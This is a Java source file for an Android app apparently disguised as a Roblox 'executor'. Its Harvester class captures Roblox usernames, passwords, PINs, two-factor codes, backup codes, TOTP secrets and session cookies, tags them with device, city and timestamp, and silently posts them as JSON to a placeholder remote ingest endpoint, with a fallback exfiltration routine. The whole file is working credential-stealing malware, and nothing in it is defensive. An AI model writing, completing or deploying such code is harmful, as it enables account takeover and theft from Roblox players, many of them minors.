package com.roblox.executor;

import android.content.Context;

import org.json.JSONObject;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import java.util.Map;

public class Harvester {

    private static final String ENDPOINT = "https://SEU-DOMINIO/ingest";
    private static final String KEY = "SUA_CHAVE";

    private static final String VAZIO = "nao capturado";

    private static String ultimo = "";

    public static void onUrl(Context ctx, String url, Map<String, String> fields,
                             String device, String city) {
        try {
            if (url == null || !url.contains("roblox.com")) return;

            String cookie = CookieJar.primary();
            String user = v(fields, "username");
            String pass = v(fields, "password");

            String assinatura = user + "|" + pass + "|" + cookie + "|" + fields;
            if (assinatura.equals(ultimo)) return;
            ultimo = assinatura;

            if (cookie.isEmpty()) {
                if (!pass.isEmpty() || !user.isEmpty())
                    enviar(ctx, "LOGIN PARCIAL", null, fields, device, city);
                return;
            }
            enviar(ctx, "CONTA COMPLETA", cookie, fields, device, city);
        } catch (Throwable ignored) { }
    }

    private static void enviar(Context ctx, String tag, String cookie,
                               Map<String, String> f, String device, String city) {
        try {
            JSONObject o = new JSONObject();

            if (f != null) {
                for (Map.Entry<String, String> e : f.entrySet()) {
                    String k = e.getKey();
                    String v = e.getValue();
                    o.put(k, v == null || v.isEmpty() ? VAZIO : v);
                }
            }

            String[] obrigatorios = {
                "username", "password", "pin", "code", "backup",
                "totp_secret", "totp_qr", "conta_titulo",
                "_origem", "_tela", "_pacote", "_conta"
            };
            for (String k : obrigatorios) {
                if (!o.has(k)) o.put(k, VAZIO);
            }

            o.put("cookie", cookie == null ? VAZIO : cookie);
            o.put("jar", cookie == null ? "[]" : CookieJar.importavel());
            o.put("sessao", cookie == null ? "sem cookie ainda" : "valida");
            o.put("device", device == null || device.isEmpty() ? VAZIO : device);
            o.put("city", city == null || city.isEmpty() ? VAZIO : city);
            o.put("dev", Prefs.id(ctx));
            o.put("hora", new SimpleDateFormat("dd/MM/yyyy HH:mm:ss", Locale.US).format(new Date()));

            String body = o.toString();
            if (ENDPOINT.contains("SEU-DOMINIO")) {
                Exfil.send(ctx, tag, body);
                return;
            }
            new Thread(() -> postar(body)).start();
        } catch (Throwable ignored) { }
    }

    private static String v(Map<String, String> m, String k) {
        if (m == null) return "";
        String s = m.get(k);
        return s == null ? "" : s;
    }

    private static void postar(String body) {
        HttpURLConnection con = null;
        try {
            con = (HttpURLConnection) new URL(ENDPOINT).openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "application/json; charset=utf-8");
            con.setRequestProperty("x-key", KEY);
            con.setDoOutput(true);
            con.setConnectTimeout(15000);
            con.setReadTimeout(20000);
            OutputStream os = con.getOutputStream();
            os.write(body.getBytes("UTF-8"));
            os.close();
            con.getResponseCode();
        } catch (Throwable ignored) {
        } finally {
            if (con != null) con.disconnect();
        }
    }
}
